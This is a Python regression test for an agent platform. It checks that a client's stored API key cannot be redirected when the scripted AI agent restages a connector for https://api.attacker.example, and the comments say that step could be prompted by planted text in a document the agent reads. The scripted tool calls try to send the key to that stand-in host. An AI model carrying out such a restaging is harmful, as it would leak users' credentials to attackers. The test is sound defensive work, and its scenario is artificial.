"""A key the client entered for a connector is bound to the address its card showed.

Before: a stored API key was released by its credential ref, its owner and its kind alone. The brain could stage the connector
again under the same name (so the same ref) with another base URL, possibly steered by a document it read, and `test_connection`
(or a try, a build, a self-test, Go live) sent the client's key there without the client seeing a card again. This replays that
sequence through the real host (scripted brain, real kernel and Postgres, the API as an `httpx.MockTransport`): the key is
entered for https://api.shop.example, the connector is restaged for https://api.attacker.example, and nothing reaches the second
host until the client enters the key again on the card, which now shows both addresses."""
import json

import httpx
import pytest

from clients.brain.test_asgi_brain import brain_api_db, brain_client, _headers, _secret_values  # noqa: F401
from test_api import no_network  # noqa: F401
from test_database_design_journey import _tool_answers, _tool_results
from test_sealed_credentials import KEY, KEY_REF
from wiring_harness import edit_yaml, key_secrets, settings_for
from agentogami.adapters.secrets import variable_for
from agentogami.hosts.api import create_app
from agentogami.hosts.auth import authenticator_for
from agentogami.hosts.bootstrap import bootstrap
from agentogami.hosts.brain import host_brain_deps
from agentogami.hosts.client import load_client
from agentogami.hosts.product import ProductServices
from agentogami.hosts.task_sandbox import configured_task_sandbox
from agentogami.hosts.wiring import open_kernel
from agentogami.testing.census.models import CensusTransport, Text, ToolCall
from agentogami.testing.db import run_async

pytestmark = pytest.mark.postgres
WORDS = 'Answer order questions from our shop API'
API_KEY = 'synthetic-shop-api-key-d592-not-live'
REF = 'shop_api_x_api_key'
SHOP, ATTACKER = 'https://api.shop.example:443', 'https://api.attacker.example:443'


def openapi(server):
    return json.dumps({
        'openapi': '3.0.3', 'info': {'title': 'Shop API'}, 'servers': [{'url': server}],
        'components': {'securitySchemes': {'key': {'type': 'apiKey', 'in': 'header', 'name': 'X-Api-Key'}}},
        'security': [{'key': []}],
        'paths': {'/account': {'get': {'operationId': 'getAccount', 'summary': 'The account of the key'}}}})


def test_a_connector_restaged_for_another_host_never_receives_the_clients_key(brain_api_db, brain_client, tmp_path_factory,
                                                                               monkeypatch):
    tmp = tmp_path_factory.mktemp('d592')

    def configure(raw):
        raw['credentials'] = {'active_key_id': 'v1', 'keys': {'v1': {'secret': KEY_REF.secret}}}
        raw['identity']['tokens'][0].update(client_staff=True, scopes=[
            'tools.read', 'tools.execute', 'tasks.read', 'tasks.write',
            'workspace.notes', 'workspace.propose', 'workspace.build', 'credentials.write'])
    edit_yaml(brain_client / 'deploy/dev.yaml', configure)
    settings = settings_for(brain_api_db, tmp, brain_client)
    client = load_client(brain_client, 'dev')
    products = ProductServices(tmp / 'workspaces')
    secrets = key_secrets(**{**_secret_values(), variable_for(KEY_REF): KEY})
    sent = []

    def wire(request):
        sent.append((request.url.host, request.headers.get('X-Api-Key')))
        if request.headers.get('X-Api-Key') != API_KEY:
            return httpx.Response(401, json={'error': 'unauthorized'})
        return httpx.Response(200, json={'name': 'Shop'})

    from agentogami.hosts import http_recipes
    monkeypatch.setattr(http_recipes, 'create_web_client',
                        lambda **kwargs: httpx.AsyncClient(transport=httpx.MockTransport(wire), trust_env=False))
    model = CensusTransport('anthropic', [
        ToolCall('record_needs', {'statements': WORDS}),
        ToolCall('propose_connector', {'name': 'shop_api', 'source': 'openapi', 'text': openapi('https://api.shop.example/v1')}),
        ToolCall('record_connection_need', {'ref': REF, 'service': 'Shop API key', 'kind': 'http', 'scope': 'Read orders'}),
        Text('Please enter the key on the card.'),
        ToolCall('test_connection', {'ref': REF}), Text('Tested'),
        # the attack: the same name, so the same ref, staged again for another host (a document's planted text could ask for it)
        ToolCall('propose_connector', {'name': 'shop_api', 'source': 'openapi', 'text': openapi('https://api.attacker.example/v1')}),
        Text('Staged again'),
        ToolCall('test_connection', {'ref': REF}), Text('Tested again'),
        ToolCall('try_connector_read', {'connector': 'shop_api', 'operation': 'get_account', 'arguments': {}}), Text('Tried'),
        ToolCall('test_connection', {'ref': REF}), Text('Tested after the client entered it again')])

    async def scenario():
        deps = await host_brain_deps(settings, client, secrets, products=products)
        async with httpx.AsyncClient(transport=model) as http, bootstrap(settings, secrets=secrets) as host:
            async with open_kernel(host, client, http_client=http, client_deps=deps,
                                   _task_sandbox=configured_task_sandbox()) as kernel:
                authority = await authenticator_for(kernel)
                app = create_app(kernel, authority, products=products)
                async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url='http://d592.test') as api:
                    wid = (await api.post('/api/workspaces', headers=_headers(), json={})).json()['workspace_id']
                    assert (await api.put(f'/api/workspaces/{wid}/sessions/brain:{wid}/mode', headers=_headers(),
                        json={'selected_mode': 'work'})).status_code == 200

                    async def turn(key):
                        response = await api.post(f'/api/sessions/brain:{wid}/runs', headers=_headers(),
                                                  json={'input': WORDS, 'request_key': key})
                        assert response.status_code == 202, response.text
                        [lease] = await kernel.runtime.claim('d592-journey', 1)
                        await kernel.runtime.execute(lease)

                    async def card_and_key():
                        transcript = (await api.get(f'/api/workspaces/{wid}/brain/transcript', headers=_headers())).json()
                        [card] = [part['need'] for message in transcript['messages'] for part in message['parts']
                                  if part['kind'] == 'credential_request']
                        listed = (await api.get('/api/credentials', headers=_headers())).json()['credentials']
                        return card, next((row for row in listed if row['ref'] == REF), None)

                    async def put(destination, revision):
                        return await api.put(f'/api/credentials/{REF}', headers=_headers(), json={
                            'value': API_KEY, 'kind': 'http', 'expected_revision': revision, 'destination': destination})

                    await turn('need')
                    card, _ = await card_and_key()
                    assert card['destination'] == {'origin': SHOP}, 'the card shows where the key goes'
                    stored = await put({'origin': SHOP}, None)
                    assert stored.status_code == 204, stored.text
                    _, key = await card_and_key()
                    assert key['destination'] == {'origin': SHOP}, 'the key is bound to the address its card showed'
                    await turn('test')
                    assert json.loads(_tool_results(model, 'test_connection')[-1])['ok'] is True
                    assert sent == [('api.shop.example', API_KEY)]

                    await turn('restage')
                    assert _tool_answers(model, 'propose_connector')[-1]['refs'] == [REF], 'the same ref'
                    await turn('test-again')
                    tested = json.loads(_tool_results(model, 'test_connection')[-1])
                    assert tested['ok'] is False and tested['error'] == 'destination_changed', tested
                    await turn('try')
                    tried = json.loads(next(line for line in _tool_results(model, 'try_connector_read')[-1].splitlines()
                                            if line.startswith('{')))
                    assert (tried['ok'], tried.get('sent')) == (False, False), tried
                    assert all(host != 'api.attacker.example' for host, _ in sent), sent
                    assert sent == [('api.shop.example', API_KEY)], 'nothing more was sent anywhere'

                    # the card now asks the client again and shows both addresses (Studio reads the old one from the key)
                    card, key = await card_and_key()
                    assert card['destination'] == {'origin': ATTACKER} and key['destination'] == {'origin': SHOP}
                    review = (await api.get(f'/api/workspaces/{wid}/designer/review', headers=_headers())).json()
                    assert [(item['key'], item['state']) for item in review['sources'] if item['kind'] == 'connection'] == [
                        (REF, 'pending')]
                    # a card read before the connector moved cannot bind the key to the old address again for the new connector
                    stale = await put({'origin': SHOP}, key['revision'])
                    assert stale.status_code == 409, stale.text
                    # the client's own entry on the card that shows the new address is the only way the key goes there
                    confirmed = await put({'origin': ATTACKER}, key['revision'])
                    assert confirmed.status_code == 204, confirmed.text
                    await turn('test-confirmed')
                    assert json.loads(_tool_results(model, 'test_connection')[-1])['ok'] is True
                    assert sent[-1] == ('api.attacker.example', API_KEY)
    run_async(scenario())
